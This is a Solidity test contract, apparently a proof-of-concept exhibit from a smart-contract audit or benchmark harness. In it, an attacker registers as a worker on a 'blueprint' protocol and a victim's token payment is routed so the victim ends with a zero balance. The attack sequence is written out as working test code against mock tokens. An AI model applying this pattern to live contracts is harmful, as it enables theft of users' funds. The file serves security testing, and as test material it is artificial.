// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L01_r1 is ExhibitHarness {
    address internal attacker = address(0xA77AC);
    address internal victim = address(0xB0B);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 100e18);
    }

    function _attackerRegisters() private {
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");
    }

    function _victimPays() private {
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), 100e18);
        blueprint.createAgentWithToken(
            keccak256("victim-project"),
            "base64Proposal",
            attacker,
            "server",
            address(mockToken)
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_mistake", 1);

        _setup();
        _attackerRegisters();

        address[] memory workers = blueprint.getWorkerAddresses();
        bool found = false;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) found = true;
        }
        assertTrue(found, "attacker not registered as worker");

        _victimPays();

        assertEq(mockToken.balanceOf(victim), 0, "victim should have lost tokens");
    }
}
